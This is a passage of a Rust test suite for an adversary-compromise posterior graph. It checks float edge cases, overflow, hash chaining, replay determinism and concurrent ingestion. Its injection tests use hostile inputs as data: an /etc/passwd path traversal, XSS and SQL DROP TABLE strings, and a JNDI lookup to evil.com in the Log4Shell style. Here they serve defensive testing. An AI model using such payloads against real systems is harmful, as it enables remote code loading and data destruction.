                obs("ext:valid", 0.5, 2, "ev-valid", "trace-valid"),
                raw_observation(f64::NAN, 2),
            ];

            let err = AdversaryGraph::replay_from(&observations)
                .expect_err("replay must reject non-finite raw observations");

            assert!(matches!(
                err,
                AdversaryGraphError::InvalidLikelihood { value } if value.is_nan()
            ));
        }

        #[test]
        fn split_weight_treats_nonfinite_likelihood_as_all_failures() {
            for value in [f64::NAN, f64::INFINITY, f64::NEG_INFINITY] {
                let (successes, failures) = split_weight(value, 17);

                assert_eq!(successes, 0);
                assert_eq!(failures, 17);
            }
        }

        #[test]
        fn chain_hash_domain_separates_rebound_string_fields() {
            let left = chain_evidence_hash("ab", "c", "trace", 0.25, 4);
            let right = chain_evidence_hash("a", "bc", "trace", 0.25, 4);

            assert!(left.starts_with("sha256:"));
            assert!(right.starts_with("sha256:"));
            assert!(!constant_time::ct_eq_bytes(
                left.as_bytes(),
                right.as_bytes()
            ));
        }

        #[test]
        fn chain_hash_domain_separates_trace_rebinding() {
            let left = chain_evidence_hash("", "ev", "trace-a", 0.75, 8);
            let right = chain_evidence_hash("", "evtrace-", "a", 0.75, 8);

            assert!(!constant_time::ct_eq_bytes(
                left.as_bytes(),
                right.as_bytes()
            ));
        }

        #[test]
        fn saturated_posterior_projection_stays_finite() {
            let node = AdversaryNode {
                alpha: u64::MAX,
                beta: u64::MAX,
                evidence_count: u64::MAX,
                last_trace_id: "trace-saturated".to_string(),
                evidence_hash: "sha256:saturated".to_string(),
            };

            let posterior = project_posterior("ext:saturated", &node);

            assert!(posterior.posterior.is_finite());
            assert!((0.0..=1.0).contains(&posterior.posterior));
            assert_eq!(posterior.evidence_count, u64::MAX);
            assert!(posterior.evidence_hash.starts_with("sha256:"));
        }

        #[test]
        fn constructor_rejects_negative_likelihood() {
            let err = AdversaryObservation::new("ext:neg", -0.001, 1, "ev-neg", "trace-neg")
                .expect_err("negative compromise likelihood must fail closed");

            assert!(matches!(
                err,
                AdversaryGraphError::InvalidLikelihood { value }
                    if value.to_bits() == (-0.001f64).to_bits()
            ));
        }

        #[test]
        fn constructor_rejects_likelihood_above_one() {
            let err = AdversaryObservation::new("ext:high", 1.001, 1, "ev-high", "trace-high")
                .expect_err("likelihood above one must fail closed");

            assert!(matches!(
                err,
                AdversaryGraphError::InvalidLikelihood { value }
                    if value.to_bits() == 1.001f64.to_bits()
            ));
        }

        #[test]
        fn ingest_revalidates_raw_negative_likelihood_without_mutating_graph() {
            let mut graph = AdversaryGraph::new();
            let observation = raw_observation(-0.5, 4);

            let err = graph
                .ingest(&observation)
                .expect_err("raw negative likelihood must be rejected at ingest");

            assert!(matches!(
                err,
                AdversaryGraphError::InvalidLikelihood { value }
                    if value.to_bits() == (-0.5f64).to_bits()
            ));
            assert!(graph.posteriors().is_empty());
        }

        #[test]
        fn ingest_revalidates_raw_above_one_likelihood_without_mutating_graph() {
            let mut graph = AdversaryGraph::new();
            let observation = raw_observation(1.5, 4);

            let err = graph
                .ingest(&observation)
                .expect_err("raw likelihood above one must be rejected at ingest");

            assert!(matches!(
                err,
                AdversaryGraphError::InvalidLikelihood { value }
                    if value.to_bits() == 1.5f64.to_bits()
            ));
            assert!(graph.posteriors().is_empty());
        }

        #[test]
        fn replay_from_rejects_raw_zero_weight_observation() {
            let observations = [
                obs("ext:valid", 0.5, 2, "ev-valid", "trace-valid"),
                raw_observation(0.5, 0),
            ];

            let err = AdversaryGraph::replay_from(&observations)
                .expect_err("replay must reject zero-weight raw observations");

            assert!(matches!(
                err,
                AdversaryGraphError::InvalidEvidenceWeight { value: 0 }
            ));
        }

        #[test]
        fn split_weight_direct_negative_likelihood_yields_all_failures() {
            let (successes, failures) = split_weight(-0.25, 9);

            assert_eq!(successes, 0);
            assert_eq!(failures, 9);
        }

        #[test]
        fn split_weight_direct_above_one_likelihood_clamps_to_weight() {
            let (successes, failures) = split_weight(1.25, 9);

            assert_eq!(successes, 9);
            assert_eq!(failures, 0);
        }

        #[test]
        fn ingest_max_weight_observation_saturates_alpha_without_overflow() {
            let mut graph = AdversaryGraph::new();

            let posterior = graph
                .ingest(&obs("ext:max-weight", 1.0, u64::MAX, "ev-max", "trace-max"))
                .expect("max-weight valid observation should saturate safely");

            assert_eq!(posterior.alpha, u64::MAX);
            assert_eq!(posterior.beta, DEFAULT_PRIOR_BETA);
            assert_eq!(posterior.evidence_count, 1);
            assert!(posterior.posterior.is_finite());
            assert!((0.0..=1.0).contains(&posterior.posterior));
        }
    }

    #[test]
    fn negative_chain_evidence_hash_with_maximum_field_lengths() {
        // Test hash chaining with very large field values
        let large_previous = "a".repeat(100000);
        let large_evidence = "b".repeat(100000);
        let large_trace = "c".repeat(100000);

        let hash = chain_evidence_hash(&large_previous, &large_evidence, &large_trace, 0.5, 42);

        assert!(hash.starts_with("sha256:"));
        assert_eq!(hash.len(), 71); // "sha256:" + 64 hex chars
        assert!(
            hash.chars()
                .skip(7)
                .all(|c| c.is_ascii_hexdigit() || c.is_ascii_lowercase())
        );
    }

    #[test]
    fn negative_chain_evidence_hash_unicode_collision_resistance() {
        // Test that Unicode normalization doesn't create hash collisions
        let nfc_evidence = "café"; // NFC normalized
        let nfd_evidence = "cafe\u{0301}"; // NFD normalized (e + combining acute)

        let hash_nfc = chain_evidence_hash("", nfc_evidence, "trace", 0.5, 1);
        let hash_nfd = chain_evidence_hash("", nfd_evidence, "trace", 0.5, 1);

        assert_ne!(hash_nfc, hash_nfd);
        assert!(!constant_time::ct_eq_bytes(
            hash_nfc.as_bytes(),
            hash_nfd.as_bytes()
        ));
    }

    #[test]
    fn negative_project_posterior_with_zero_total_returns_uninformative_prior() {
        let zero_node = AdversaryNode {
            alpha: 0,
            beta: 0,
            evidence_count: 0,
            last_trace_id: "zero-trace".to_string(),
            evidence_hash: "zero-hash".to_string(),
        };

        let posterior = project_posterior("ext:zero", &zero_node);

        assert_eq!(posterior.posterior, 0.5); // Uninformative prior
        assert!(posterior.posterior.is_finite());
        assert!((0.0..=1.0).contains(&posterior.posterior));
    }

    #[test]
    fn negative_adversary_graph_with_massive_principal_count() {
        let mut graph = AdversaryGraph::new();

        // Add many principals to test memory behavior
        for i in 0..10000 {
            let principal = format!("ext:principal_{:06}", i);
            graph
                .ingest(&obs(&principal, 0.1, 1, "ev-mass", "trace-mass"))
                .unwrap();
        }

        let posteriors = graph.posteriors();
        assert_eq!(posteriors.len(), 10000);

        // Verify all posteriors are valid
        for posterior in &posteriors {
            assert!(posterior.posterior.is_finite());
            assert!((0.0..=1.0).contains(&posterior.posterior));
            assert!(posterior.principal_id.starts_with("ext:principal_"));
        }
    }

    #[test]
    fn negative_replay_from_with_extreme_ordering_edge_cases() {
        // Test replay with identical principal_id, trace_id, evidence_ref to stress sort stability
        let observations = vec![
            obs("ext:identical", 0.1, 1, "ev-same", "trace-same"),
            obs("ext:identical", 0.2, 2, "ev-same", "trace-same"),
            obs("ext:identical", 0.3, 3, "ev-same", "trace-same"),
        ];

        let graph = AdversaryGraph::replay_from(&observations).unwrap();
        let posteriors = graph.posteriors();

        assert_eq!(posteriors.len(), 1);
        let posterior = &posteriors[0];
        assert_eq!(posterior.evidence_count, 3);
        assert!(posterior.posterior.is_finite());
    }

    #[test]
    fn negative_split_weight_floating_point_precision_edge_cases() {
        // Test with values that might cause precision issues
        let precision_cases = [
            (f64::EPSILON, 1000),
            (1.0 - f64::EPSILON, 1000),
            (0.1 + 0.2, 1000), // Classic floating point precision issue
            (1.0 / 3.0, 999),  // Repeating decimal
        ];

        for (likelihood, weight) in precision_cases {
            let (successes, failures) = split_weight(likelihood, weight);

            assert!(successes <= weight);
            assert_eq!(successes + failures, weight);
            assert!(successes.saturating_add(failures) == weight);
        }
    }

    #[test]
    fn negative_observation_with_control_character_injection() {
        // Test with control characters in string fields
        let obs_with_controls = AdversaryObservation::new(
            "ext:control\0injection\r\n",
            0.5,
            1,
            "ev\tcontrol\x00ref",
            "trace\nwith\rcontrol\x1f",
        )
        .unwrap();

        let mut graph = AdversaryGraph::new();
        let posterior = graph.ingest(&obs_with_controls).unwrap();

        assert_eq!(posterior.principal_id, "ext:control\0injection\r\n");
        assert!(posterior.evidence_hash.starts_with("sha256:"));
        assert_eq!(posterior.last_trace_id, "trace\nwith\rcontrol\x1f");
    }

    #[test]
    fn negative_validate_observation_subnormal_float_boundaries() {
        // Test with subnormal float values near zero
        let subnormal_cases = [
            f64::MIN_POSITIVE,
            f64::MIN_POSITIVE / 2.0,
            2.0 * f64::MIN_POSITIVE,
            -f64::MIN_POSITIVE,
        ];

        for likelihood in subnormal_cases {
            let result = validate_observation(likelihood, 1);

            if likelihood >= 0.0 && likelihood <= 1.0 && likelihood.is_finite() {
                assert!(result.is_ok(), "Subnormal {} should be valid", likelihood);
            } else {
                assert!(
                    result.is_err(),
                    "Invalid subnormal {} should be rejected",
                    likelihood
                );
            }
        }
    }

    #[test]
    fn negative_serialization_round_trip_with_extreme_values() {
        let extreme_observation = AdversaryObservation {
            principal_id: "\u{10FFFF}".repeat(1000), // Max Unicode codepoint repeated
            likelihood_compromise: f64::MIN_POSITIVE,
            evidence_weight: u64::MAX,
            evidence_ref: "\0".repeat(1000), // Null bytes
            trace_id: "🚀".repeat(1000),     // Emoji
        };

        // Test serialization doesn't panic
        let serialized = serde_json::to_string(&extreme_observation).unwrap();
        assert!(!serialized.is_empty());

        // Test deserialization round-trip
        let deserialized: AdversaryObservation = serde_json::from_str(&serialized).unwrap();
        assert_eq!(extreme_observation, deserialized);
    }

    #[test]
    fn negative_evidence_chain_with_hash_collision_attempts() {
        // Test potential hash collision scenarios with similar inputs
        let collision_attempts = [
            ("prev_a", "evidence_b", "trace"),
            ("prev_", "aevidence_b", "trace"),
            ("pre", "v_aevidence_b", "trace"),
            ("", "prev_aevidence_b", "trace"),
        ];

        let mut hashes = std::collections::BTreeSet::new();
        for (prev, ev, trace) in collision_attempts {
            let hash = chain_evidence_hash(prev, ev, trace, 0.5, 42);
            assert!(hashes.insert(hash), "Hash collision detected");
        }

        assert_eq!(hashes.len(), collision_attempts.len());
    }

    #[test]
    fn negative_topology_edge_weight_with_denormal_and_zero_values() {
        // Test edge weight clamping with denormal values
        let edge_cases = [
            (0.0, 0.0),
            (-0.0, 0.0),                                        // Negative zero
            (f64::MIN_POSITIVE / 2.0, f64::MIN_POSITIVE / 2.0), // Subnormal
            (f64::from_bits(1), f64::from_bits(1)),             // Smallest positive denormal
        ];

        for (input, expected) in edge_cases {
            let result = clamp_edge_weight(input);
            assert_eq!(result, expected, "Failed for input {}", input);
            assert!(result.is_finite());
            assert!(result >= 0.0);
            assert!(result <= 1.0);
        }
    }

    #[test]
    fn negative_rank_convergence_with_all_zero_weights() {
        // Test rank convergence when all edges have zero weight
        let topology = [
            edge("ext:a", "ext:b", 0.0),
            edge("ext:b", "ext:c", -1.0),     // Will be clamped to 0.0
            edge("ext:c", "ext:a", f64::NAN), // Will be clamped to 0.0
        ];

        let ranks = converge_topology_rank(&topology, 10);
        let total: f64 = ranks.values().sum();

        // Should maintain uniform distribution when no edges have weight
        assert!((total - 1.0).abs() < 1e-9);
        assert!(ranks.values().all(|r| (r - 1.0 / 3.0).abs() < 1e-6));
    }

    #[test]
    fn negative_adversary_posterior_arithmetic_overflow_scenarios() {
        let overflow_node = AdversaryNode {
            alpha: u64::MAX - 1,
            beta: 1,
            evidence_count: u64::MAX,
            last_trace_id: "overflow-test".to_string(),
            evidence_hash: "overflow-hash".to_string(),
        };

        let posterior = project_posterior("ext:overflow", &overflow_node);

        // Should handle near-overflow arithmetic safely
        assert!(posterior.posterior.is_finite());
        assert!((0.0..=1.0).contains(&posterior.posterior));
        assert!(posterior.posterior > 0.9); // Should be very high with these values
        assert_eq!(posterior.evidence_count, u64::MAX);
    }
}

#[cfg(test)]
mod adversary_graph_comprehensive_attack_resistance_and_boundary_tests {
    use super::*;
    use crate::lock_utils;
    use std::collections::HashSet;
    use std::sync::{Arc, Mutex, MutexGuard};
    use std::thread;

    fn lock_test_mutex<'a, T>(mutex: &'a Arc<Mutex<T>>, context: &str) -> MutexGuard<'a, T> {
        lock_utils::try_lock(mutex.as_ref(), context).expect(context)
    }

    #[test]
    fn negative_floating_point_precision_and_nan_infinity_injection_comprehensive() {
        let mut graph = AdversaryGraph::new();

        // Test 1: Comprehensive floating point edge cases and injection attacks
        let float_attack_vectors = vec![
            // Standard NaN varieties
            f64::NAN,
            f64::INFINITY,
            f64::NEG_INFINITY,
            // Constructed NaN patterns (different bit representations)
            f64::from_bits(0x7ff8000000000001), // SNaN
            f64::from_bits(0x7ffc000000000000), // QNaN
            f64::from_bits(0xfff8000000000001), // Negative SNaN
            f64::from_bits(0xfffc000000000000), // Negative QNaN
            // Extreme finite values
            f64::MAX,
            f64::MIN,
            f64::MIN_POSITIVE,
            -f64::MAX,
            1e308,  // Near overflow
            1e-308, // Near underflow
            -1e308, // Negative near overflow
            // Boundary violations
            1.0000000000000001,  // Just above 1.0
            -0.0000000000000001, // Just below 0.0
            2.0,                 // Well above range
            -1.0,                // Well below range
            100.0,               // Far outside range
            -100.0,              // Far outside negative range
            // Precision edge cases
            0.9999999999999999, // Near 1.0
            0.0000000000000001, // Near 0.0
            0.5 + f64::EPSILON, // Just above 0.5
            0.5 - f64::EPSILON, // Just below 0.5
            // Values that could cause arithmetic issues
            1.0 / 3.0,                  // Repeating decimal
            std::f64::consts::PI - 3.0, // Irrational remainder
        ];

        for (idx, malicious_likelihood) in float_attack_vectors.iter().enumerate() {
            let observation_result = AdversaryObservation::new(
                format!("float_attack_{}", idx),
                *malicious_likelihood,
                100, // Valid weight
                format!("evidence_ref_{}", idx),
                format!("trace_{}", idx),
            );

            match observation_result {
                Ok(observation) => {
                    // If observation creation succeeds, ingestion should handle it gracefully
                    let ingest_result = graph.ingest(&observation);

                    match ingest_result {
                        Ok(posterior) => {
                            // Should produce valid posterior despite malicious likelihood
                            assert!(
                                posterior.posterior.is_finite(),
                                "Posterior should be finite for attack {}: {}",
                                idx,
                                malicious_likelihood
                            );
                            assert!(
                                (0.0..=1.0).contains(&posterior.posterior),
                                "Posterior should be in valid range for attack {}: {}",
                                idx,
                                posterior.posterior
                            );
                        }
                        Err(AdversaryGraphError::InvalidLikelihood { value }) => {
                            // Expected rejection of invalid likelihood
                            assert!(
                                !value.is_finite() || !((0.0..=1.0).contains(&value)),
                                "Should reject invalid likelihood for attack {}: {}",
                                idx,
                                value
                            );
                        }
                        Err(other) => {
                            panic!("Unexpected error for float attack {}: {:?}", idx, other);
                        }
                    }
                }
                Err(AdversaryGraphError::InvalidLikelihood { .. }) => {
                    // Expected validation failure for invalid likelihoods
                }
                Err(other) => {
                    panic!(
                        "Unexpected observation error for float attack {}: {:?}",
                        idx, other
                    );
                }
            }
        }

        // Test 2: Arithmetic operation result validation
        let arithmetic_test_cases = vec![
            (1.0, u64::MAX),            // Maximum weight multiplication
            (0.0, u64::MAX),            // Zero likelihood with max weight
            (0.5, 1),                   // Minimal non-zero computation
            (0.999999999999, u64::MAX), // Near-one with large weight
            (f64::MIN_POSITIVE, 1),     // Tiny likelihood
        ];

        for (likelihood, weight) in arithmetic_test_cases {
            let observation = AdversaryObservation::new(
                "arithmetic_test",
                likelihood,
                weight,
                "arithmetic_evidence",
                "arithmetic_trace",
            )
            .unwrap();

            let result = graph.ingest(&observation);
            if let Ok(posterior) = result {
                assert!(
                    posterior.posterior.is_finite(),
                    "Arithmetic result should be finite: likelihood={}, weight={}",
                    likelihood,
                    weight
                );
                assert!(
                    (0.0..=1.0).contains(&posterior.posterior),
                    "Arithmetic result should be in valid range: {}",
                    posterior.posterior
                );
            }
        }

        // Test 3: Cumulative precision degradation over many operations
        for i in 0..10000 {
            let small_likelihood = 1e-15; // Very small but finite
            let observation = AdversaryObservation::new(
                "precision_degradation",
                small_likelihood,
                1,
                format!("evidence_{}", i),
                format!("trace_{}", i),
            )
            .unwrap();

            if let Ok(posterior) = graph.ingest(&observation) {
                assert!(
                    posterior.posterior.is_finite(),
                    "Precision should not degrade to non-finite at iteration {}",
                    i
                );
                assert!(
                    posterior.posterior >= 0.0 && posterior.posterior <= 1.0,
                    "Precision degradation should not escape valid range at iteration {}",
                    i
                );
            }
        }
    }

    #[test]
    fn negative_evidence_weight_boundary_and_overflow_attack_resistance() {
        let mut graph = AdversaryGraph::new();

        // Test 1: Evidence weight boundary conditions and overflow attacks
        let weight_attack_vectors = vec![
            0,                   // Invalid: zero weight
            1,                   // Minimal valid
            u64::MAX,            // Maximum possible
            u64::MAX - 1,        // Near maximum
            1000000000000000000, // Large but not maximum
        ];

        for (idx, weight) in weight_attack_vectors.iter().enumerate() {
            let observation_result = AdversaryObservation::new(
                format!("weight_attack_{}", idx),
                0.5, // Valid likelihood
                *weight,
                format!("evidence_{}", idx),
                format!("trace_{}", idx),
            );

            match observation_result {
                Ok(observation) => {
                    let ingest_result = graph.ingest(&observation);

                    match ingest_result {
                        Ok(posterior) => {
                            // Should handle large weights without overflow
                            assert!(
                                posterior.evidence_count >= 1,
                                "Evidence count should increase for weight {}",
                                weight
                            );
                            assert!(
                                posterior.alpha.saturating_add(posterior.beta) > 0,
                                "Alpha + beta should be positive for weight {}",
                                weight
                            );
                            assert!(
                                posterior.posterior.is_finite(),
                                "Posterior should remain finite for weight {}",
                                weight
                            );
                        }
                        Err(error) => {
                            panic!("Unexpected ingest error for weight {}: {:?}", weight, error);
                        }
                    }
                }
                Err(AdversaryGraphError::InvalidEvidenceWeight { value }) => {
                    // Expected for zero weight
                    assert_eq!(value, 0, "Should reject zero weight");
                }
                Err(other) => {
                    panic!(
                        "Unexpected observation error for weight {}: {:?}",
                        weight, other
                    );
                }
            }
        }

        // Test 2: Cumulative weight overflow protection
        let principals = (0..100)
            .map(|i| format!("overflow_principal_{}", i))
            .collect::<Vec<_>>();

        for principal in &principals {
            for iteration in 0..1000 {
                let observation = AdversaryObservation::new(
                    principal.clone(),
                    0.1,             // Low likelihood to test beta accumulation
                    u64::MAX / 1000, // Large weight that could cause overflow
                    format!("overflow_evidence_{}_{}", principal, iteration),
                    format!("overflow_trace_{}_{}", principal, iteration),
                )
                .unwrap();

                let result = graph.ingest(&observation);
                if let Ok(posterior) = result {
                    // Verify no overflow occurred
                    assert!(
                        posterior.alpha != u64::MAX || posterior.beta != u64::MAX,
                        "Should use saturating arithmetic to prevent overflow"
                    );
                    assert!(
                        posterior.evidence_count <= 1000,
                        "Evidence count should match iterations: {}",
                        posterior.evidence_count
                    );
                } else {
                    break; // Stop if we hit an error condition
                }
            }
        }

        // Test 3: Weight split function edge cases
        let split_test_cases = vec![
            (0.0, 1000),     // Zero likelihood
            (1.0, 1000),     // Full likelihood
            (0.5, 1),        // Minimal weight
            (0.5, u64::MAX), // Maximum weight
            (0.33333, 3),    // Non-round split
            (0.99999, 1),    // Near-one likelihood
            (0.00001, 1),    // Near-zero likelihood
        ];

        for (likelihood, weight) in split_test_cases {
            let (successes, failures) = split_weight(likelihood, weight);

            // Verify weight conservation
            assert_eq!(
                successes + failures,
                weight,
                "Weight should be conserved: {}+{}={} (expected {})",
                successes,
                failures,
                successes + failures,
                weight
            );

            // Verify reasonable distribution
            if likelihood == 0.0 {
                assert_eq!(
                    successes, 0,
                    "Zero likelihood should produce zero successes"
                );
            } else if likelihood == 1.0 {
                assert_eq!(failures, 0, "Full likelihood should produce zero failures");
            }
        }
    }

    #[test]
    fn negative_principal_id_injection_and_unicode_attack_comprehensive() {
        let mut graph = AdversaryGraph::new();

        // Test 1: Principal ID injection and Unicode attacks
        let principal_attack_vectors: Vec<String> = vec![
            // Control character injection
            "principal\r\n\t\x08attack".to_string(),
            "principal\x00null\x01injection".to_string(),
            "principal\x1b[31mANSI\x1b[0mattack".to_string(),
            // Unicode attacks
            "principal\u{202E}ecneics\u{202D}normal".to_string(), // BiDi override
            "principal\u{FEFF}\u{200B}\u{200C}invisible".to_string(), // Invisible characters
            "principal\u{10FFFF}\u{E000}\u{FDD0}private".to_string(), // Private use/noncharacters
            // Path traversal attempts
            "../../../etc/passwd".to_string(),
            "..\\windows\\system32\\config".to_string(),
            "principal/../../inject".to_string(),
            // XSS and injection patterns
            "<script>alert('principal')</script>".to_string(),
            "'; DROP TABLE principals; --".to_string(),
            "${jndi:ldap://evil.com/principal}".to_string(),
            // Very long IDs
            "x".repeat(1000000),       // 1MB principal ID
            "\u{1F4A9}".repeat(10000), // Emoji flood
            // Empty and whitespace
            "".to_string(),
            " ".to_string(),
            "\t\r\n\0".to_string(),
            "\u{3000}".to_string(), // Ideographic space
            // JSON/XML injection
            "{\"malicious\": \"json\"}".to_string(),
            "<xml>attack</xml>".to_string(),
            "normal\"injection".to_string(),
            // Homograph attacks
            "аdmin".to_string(),     // Cyrillic 'а' instead of Latin 'a'
            "prіncipal".to_string(), // Cyrillic 'і' instead of Latin 'i'
            "prinсipal".to_string(), // Cyrillic 'с' instead of Latin 'c'
        ];

        for (idx, malicious_id) in principal_attack_vectors.iter().enumerate() {
            let observation = AdversaryObservation::new(
                malicious_id.clone(),
                0.5, // Valid likelihood
                100, // Valid weight
                format!("evidence_{}", idx),
                format!("trace_{}", idx),
            )
            .unwrap();

            let result = graph.ingest(&observation);

            match result {
                Ok(posterior) => {
                    // If ingestion succeeds, verify data integrity
                    assert_eq!(
                        posterior.principal_id,
                        *malicious_id,
                        "Principal ID should be preserved exactly: '{}'",
                        malicious_id.escape_debug()
                    );
                    assert!(
                        posterior.posterior.is_finite(),
                        "Posterior should be valid for principal: '{}'",
                        malicious_id.escape_debug()
                    );
                }
                Err(error) => {
                    // Some extreme cases may be rejected - ensure error is meaningful
                    assert!(
                        !error.to_string().is_empty(),
                        "Error should be meaningful for principal '{}': {:?}",
                        malicious_id.escape_debug(),
                        error
                    );
                }
            }
        }

        // Test 2: Evidence reference and trace ID injection
        let ref_trace_attacks = vec![
            (
                "evidence\x00null".to_string(),
                "trace\r\ninjection".to_string(),
            ),
            (
                "evidence\u{202E}spoofed".to_string(),
                "trace\u{FEFF}invisible".to_string(),
            ),
            (
                "<script>evidence</script>".to_string(),
                "'; DROP trace; --".to_string(),
            ),
            ("evidence".repeat(100000), "trace".repeat(100000)),
            (
                format!("evi{}dence", String::from_utf8_lossy(&[0xED, 0xA0, 0x80])),
                format!("tra{}ce", String::from_utf8_lossy(&[0xED, 0xBF, 0xBF])),
            ),
        ];

        for (evidence_ref, trace_id) in &ref_trace_attacks {
            let observation = AdversaryObservation::new(
                "injection_test_principal",
                0.3,
                50,
                evidence_ref.as_str(),
                trace_id.as_str(),
            )
            .unwrap();

            let result = graph.ingest(&observation);
            if let Ok(posterior) = result {
                assert_eq!(
                    posterior.last_trace_id,
                    *trace_id,
                    "Trace ID should be preserved: '{}'",
                    trace_id.escape_debug()
                );
                assert!(
                    !posterior.evidence_hash.is_empty(),
                    "Evidence hash should be generated despite malicious input"
                );
            }
        }

        // Test 3: Concurrent principal creation with similar/confusing names
        let confusing_principals = vec![
            "user_1",
            "user_2",
            "user_3", // Similar names
            "user",
            "user_",
            "user__", // Subtle variations
            "admin",
            "аdmin",
            "admin_", // Homograph variations
            "test\u{200B}",
            "test",
            "test\u{FEFF}", // Invisible character variations
        ];

        let graph_arc = Arc::new(Mutex::new(AdversaryGraph::new()));
        let results = Arc::new(Mutex::new(Vec::new()));

        // Create observations for confusing principals concurrently
        let principal_count = confusing_principals.len();
        let handles: Vec<_> = confusing_principals
            .into_iter()
            .enumerate()
            .map(|(idx, principal)| {
                let graph_clone = graph_arc.clone();
                let results_clone = results.clone();

                thread::spawn(move || {
                    let observation = AdversaryObservation::new(
                        principal,
                        0.4,
                        10,
                        format!("concurrent_evidence_{}", idx),
                        format!("concurrent_trace_{}", idx),
                    )
                    .unwrap();

                    let result = {
                        let mut graph_guard =
                            lock_test_mutex(&graph_clone, "adversary graph concurrency mutex");
                        graph_guard.ingest(&observation)
                    };

                    {
                        let mut results =
                            lock_test_mutex(&results_clone, "adversary graph result mutex");
                        push_bounded(&mut *results, (principal, result), 100);
                    }
                })
            })
            .collect();

        // Wait for all threads
        for handle in handles {
            handle.join().expect("Thread should complete");
        }

        let final_results = lock_test_mutex(&results, "adversary graph final results mutex");
        let final_graph = lock_test_mutex(&graph_arc, "adversary graph final graph mutex");
        assert_eq!(final_results.len(), principal_count);
        for (principal, result) in final_results.iter() {
            let posterior = result
                .as_ref()
                .expect("valid observation should be ingested");
            assert_eq!(posterior.principal_id, *principal);
            assert_eq!(posterior.evidence_count, 1);
        }

        // Verify all principals are distinct in the final graph
        let posteriors = final_graph.posteriors();
        let mut seen_principals = HashSet::new();

        for posterior in &posteriors {
            assert!(
                seen_principals.insert(posterior.principal_id.clone()),
                "Principal ID should be unique: '{}'",
                posterior.principal_id.escape_debug()
            );
        }

        // Verify reasonable number of distinct principals created
        assert!(
            seen_principals.len() >= 8,
            "Should have created multiple distinct principals: {}",
            seen_principals.len()
        );
    }

    #[test]
    fn negative_evidence_hash_collision_and_chaining_attack_resistance() {
        let mut graph = AdversaryGraph::new();

        // Test 1: Evidence hash collision attempts and chain integrity
        let hash_collision_attempts = vec![
            // Identical content with different trace IDs
            ("evidence_1", "trace_A", "evidence_1", "trace_B"),
            // Content designed to confuse hash function
            ("abc", "def", "ab", "cdef"),
            // Length extension attacks
            ("data", "", "data\x00", "padding"),
            // Unicode normalization attacks
            ("café", "trace", "cafe\u{0301}", "trace"),
            // Empty content variations
            ("", "", "\x00", ""),
        ];

        for (evidence_1, trace_1, evidence_2, trace_2) in hash_collision_attempts {
            let obs_1 =
                AdversaryObservation::new("collision_test", 0.3, 100, evidence_1, trace_1).unwrap();

            let obs_2 =
                AdversaryObservation::new("collision_test", 0.7, 100, evidence_2, trace_2).unwrap();

            let result_1 = graph.ingest(&obs_1).unwrap();
            let result_2 = graph.ingest(&obs_2).unwrap();

            // Hash chains should be different for different evidence
            if evidence_1 != evidence_2 || trace_1 != trace_2 {
                assert_ne!(
                    result_1.evidence_hash, result_2.evidence_hash,
                    "Different evidence should produce different hashes: '{}+{}' vs '{}+{}'",
                    evidence_1, trace_1, evidence_2, trace_2
                );
            }

            // Hash should be deterministic and non-empty
            assert!(
                !result_2.evidence_hash.is_empty(),
                "Evidence hash should not be empty"
            );
            assert!(
                result_2.evidence_hash.len() >= 32,
                "Evidence hash should be reasonable length: {}",
                result_2.evidence_hash.len()
            );
        }

        // Test 2: Hash chain order dependence
        let mut graph_a = AdversaryGraph::new();
        let mut graph_b = AdversaryGraph::new();

        let evidence_sequence = vec![
            ("evidence_alpha", "trace_1"),
            ("evidence_beta", "trace_2"),
            ("evidence_gamma", "trace_3"),
        ];

        // Add in forward order
        for (evidence, trace) in &evidence_sequence {
            let obs = AdversaryObservation::new("order_test", 0.5, 50, *evidence, *trace).unwrap();
            let _ = graph_a.ingest(&obs);
        }

        // Add in reverse order
        for (evidence, trace) in evidence_sequence.iter().rev() {
            let obs = AdversaryObservation::new("order_test", 0.5, 50, *evidence, *trace).unwrap();
            let _ = graph_b.ingest(&obs);
        }

        let posterior_a = graph_a.posteriors()[0].clone();
        let posterior_b = graph_b.posteriors()[0].clone();

        // Different ingestion orders should produce different evidence hashes
        // but same posterior values (since we use same likelihood/weight)
        assert_ne!(
            posterior_a.evidence_hash, posterior_b.evidence_hash,
            "Different ingestion orders should produce different evidence hashes"
        );
        assert_eq!(
            posterior_a.posterior, posterior_b.posterior,
            "Same evidence should produce same posterior regardless of order"
        );

        // Test 3: Large-scale hash collision resistance
        let mut seen_hashes = HashSet::new();
        let collision_test_count = 10000;

        for i in 0..collision_test_count {
            let obs = AdversaryObservation::new(
                format!("hash_test_{}", i),
                (i as f64) / (collision_test_count as f64), // Varying likelihood
                (i % 1000) + 1,                             // Varying weight
                format!("evidence_{}", i),
                format!("trace_{}", i),
            )
            .unwrap();

            if let Ok(posterior) = graph.ingest(&obs) {
                assert!(
                    seen_hashes.insert(posterior.evidence_hash.clone()),
                    "Hash collision detected at iteration {}: {}",
                    i,
                    posterior.evidence_hash
                );
            }
        }

        assert!(
            seen_hashes.len() as u64 > collision_test_count / 2,
            "Should generate diverse hashes: {} unique out of {}",
            seen_hashes.len(),
            collision_test_count
        );
    }

    #[test]
    fn negative_graph_replay_and_determinism_attack_comprehensive() {
        // Test 1: Replay determinism with malicious observation ordering
        let base_observations = vec![
            AdversaryObservation::new("principal_A", 0.2, 100, "evidence_1", "trace_1").unwrap(),
            AdversaryObservation::new("principal_B", 0.8, 50, "evidence_2", "trace_2").unwrap(),
            AdversaryObservation::new("principal_A", 0.6, 200, "evidence_3", "trace_3").unwrap(),
            AdversaryObservation::new("principal_C", 0.4, 75, "evidence_4", "trace_4").unwrap(),
            AdversaryObservation::new("principal_B", 0.3, 150, "evidence_5", "trace_5").unwrap(),
        ];

        // Test multiple permutations to ensure deterministic sorting
        let permutations = vec![
            base_observations.clone(),
            {
                let mut rev = base_observations.clone();
                rev.reverse();
                rev
            },
            {
                let mut shuffled = base_observations.clone();
                // Simple deterministic shuffle based on indices
                shuffled.swap(0, 2);
                shuffled.swap(1, 4);
                shuffled
            },
        ];

        let mut replay_results = Vec::new();

        for (perm_idx, observations) in permutations.iter().enumerate() {
            let graph_result = AdversaryGraph::replay_from(observations);
            assert!(
                graph_result.is_ok(),
                "Replay should succeed for permutation {}",
                perm_idx
            );

            let graph = graph_result.unwrap();
            let posteriors = graph.posteriors();

            push_bounded(&mut replay_results, posteriors, 50);
        }

        // All permutations should produce identical results
        for i in 1..replay_results.len() {
            assert_eq!(
                replay_results[0].len(),
                replay_results[i].len(),
                "Permutation {} should have same number of posteriors",
                i
            );

            for j in 0..replay_results[0].len() {
                let ref_posterior = &replay_results[0][j];
                let test_posterior = &replay_results[i][j];

                assert_eq!(
